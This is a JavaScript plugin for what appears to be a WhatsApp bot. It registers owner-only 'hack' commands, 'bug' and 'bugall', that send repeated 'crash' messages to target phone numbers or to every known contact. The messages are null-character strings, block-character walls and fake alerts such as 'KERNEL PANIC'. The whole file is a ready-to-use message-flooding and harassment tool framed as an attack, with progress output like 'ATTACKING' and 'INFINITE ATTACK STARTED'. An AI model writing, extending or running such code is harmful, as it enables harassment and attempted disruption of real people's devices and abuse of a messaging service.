'use strict';

const readline = require('readline');
const { getSetting, needOwner, norm, toJid } = require('../lib/core');
const { registerCommand } = require('../lib/registry');

// COLORS
const colors = {
  reset: '\x1b[0m', brightRed: '\x1b[91m', brightGreen: '\x1b[92m', 
  brightCyan: '\x1b[96m', bold: '\x1b[1m'
};

// INFINITE LOOP / ZERO BYTE PAYLOAD GENERATOR
function generateCrashPayload(mode) {
  // MODE 11: Zero-Byte Spam (Fills memory with empty data)
  if (mode === '11') {
    let msg = "";
    for(let i=0; i<50; i++) {
      msg += "\u0000"; // Null character
    }
    return msg + "⚠️ CRASH ⚠️";
  }
  
  // MODE 12: Infinite Loop Text (Visual Freeze)
  if (mode === '12') {
    const loopChar = "█".repeat(30);
    return `${loopChar}\n${loopChar}\n${loopChar}\nSYSTEM HALTED`;
  }

  // Standard Crash Texts
  const texts = [
    "💀 SYSTEM FAILURE 💀",
    "⚠️ DATA CORRUPT ⚠️",
    "🔥 KERNEL PANIC 🔥",
    "📉 CPU OVERHEAT 📉",
    "🚫 ACCESS DENIED 🚫",
    "💾 DISK READ ERROR 💾",
    "⚡ VOLTAGE SPIKE ⚡",
    "👻 GHOST MODE 👻"
  ];
  return texts[Math.floor(Math.random() * texts.length)];
}

async function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

async function bugNumber(number, mode = '1', count = 10, sock = null) {
  const cleanNum = norm(number);
  if (!cleanNum || cleanNum.length < 7) throw new Error(`Invalid: ${number}`);
  
  const targetJid = toJid(cleanNum);
  console.log(`${colors.brightCyan}[+] ATTACKING: +${cleanNum} [Mode: ${mode}]${colors.reset}`);

  let sent = 0;
  let failed = 0;

  for (let i = 0; i < count; i++) {
    try {
      // Fast send for crash effect
      const msg = generateCrashPayload(mode);
      
      await sock.sendMessage(targetJid, { text: msg });
      sent++;
      
      process.stdout.write(`${colors.brightGreen}.${colors.reset}`);
      
      // Very short delay for infinite feel
      await sleep(500); 
    } catch (e) {
      failed++;
      if (failed > 5) break;
    }
  }
  
  console.log(`\n[${colors.green}Done${colors.reset}] Sent: ${sent}, Fail: ${failed}`);
  return { sent, failed };
}

async function multiBug(numbers, mode = '1', count = 10, sock = null) {
  const results = [];
  for (const num of numbers) {
    const res = await bugNumber(num, mode, count, sock);
    results.push(res);
    await sleep(1000);
  }
  return results;
}

// ================= COMMAND REGISTRATION =================

function parseArgs(ctx) {
  const args = String(ctx.text || '').trim().split(/\s+/);
  const nums = args.filter(a => /^\d+$/.test(a) && a.length >= 7);
  
  let mode = '1';
  let count = 10;
  
  if (args.length >= 2) {
      const lastArg = args[args.length - 1];
      if (/^\d+$/.test(lastArg)) {
          count = parseInt(lastArg);
          if (args.length >= 3 && /^\d+$/.test(args[args.length - 2])) {
               mode = args[args.length - 2];
          }
      }
  }

  return { numbers: [...new Set(nums)], mode, count };
}

registerCommand({
  name: 'bug',
  category: 'hack',
  ownerOnly: true,
  handler: async (ctx) => {
    if (!(await needOwner(ctx))) return;
    
    const { numbers, mode, count } = parseArgs(ctx);
    
    if (!numbers.length) {
       return ctx.reply(`*INFINITE BUG BOT 2027*\nUsage: .bug <number> [mode] [count]\n*Modes:* 11 (Zero-Byte), 12 (Loop Crash)`);
    }

    await ctx.reply(`🚀 *INFINITE ATTACK STARTED*\nTarget: ${numbers.length}\nMode: ${mode}\nCount: ${count}`);
    
    const results = await multiBug(numbers, mode, count, ctx.sock);
    const totalSent = results.reduce((a, b) => a + b.sent, 0);
    
    ctx.reply(`✅ *COMPLETE*\nMessages Sent: ${totalSent}`);
  }
});

registerCommand({
  name: 'bugall',
  category: 'hack',
  ownerOnly: true,
  handler: async (ctx) => {
    if (!(await needOwner(ctx))) return;
    const known = getSetting('global', 'knownPrivateJids', []);
    const nums = [...new Set(known.map(norm).filter(n => n && n.length >= 7))];
    
    if (!nums.length) return ctx.reply("No contacts found.");
    
    await ctx.reply(`🚀 BUGING ${nums.length} USERS...`);
    await multiBug(nums, '11', 5, ctx.sock);
    ctx.reply("✅ BUGALL DONE");
  }
});

module.exports = { bugNumber, multiBug };